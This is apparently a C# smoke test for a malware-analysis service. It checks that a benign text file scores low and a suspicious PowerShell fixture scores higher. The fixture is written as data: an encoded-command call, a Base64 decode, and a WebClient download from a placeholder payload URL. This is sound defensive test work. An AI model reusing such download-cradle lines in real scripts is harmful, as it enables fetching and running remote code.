using RedShield.Desktop.Services;

var root = Path.Combine(Path.GetTempPath(), "RedShield-AI-Smoke-" + Guid.NewGuid().ToString("N"));
Directory.CreateDirectory(root);
try
{
    var analyzer = new AiDefenseService();
    var harmless = Path.Combine(root, "harmless.txt");
    await File.WriteAllTextAsync(harmless, "RED SHIELD AI analyzer benign smoke fixture. No commands or executable bytes.");
    var safe = await analyzer.AnalyzeFileAsync(harmless);
    if (safe.Sha256.Length != 64 || safe.RiskScore > 25)
        throw new InvalidOperationException($"Benign fixture failed: hash={safe.Sha256.Length}, risk={safe.RiskScore}.");

    var suspicious = Path.Combine(root, "review-me.ps1");
    await File.WriteAllTextAsync(suspicious,
        "$x = 'sample'; powershell -EncodedCommand RwBlAHQALQBTAGUAcgB2AGkAYwBlAA==; " +
        "[System.Convert]::FromBase64String('AA=='); (New-Object Net.WebClient).DownloadString('https://example.invalid/payload')");
    var risky = await analyzer.AnalyzeFileAsync(suspicious);
    if (risky.Sha256.Length != 64 || risky.RiskScore <= safe.RiskScore || risky.Evidence.Count == 0)
        throw new InvalidOperationException($"Suspicious fixture was not differentiated: safe={safe.RiskScore}, suspicious={risky.RiskScore}.");

    Console.WriteLine($"AI analyzer smoke test passed. benign={safe.RiskScore}, suspicious={risky.RiskScore}, evidence={risky.Evidence.Count}.");
}
finally
{
    try { Directory.Delete(root, recursive: true); } catch { }
}
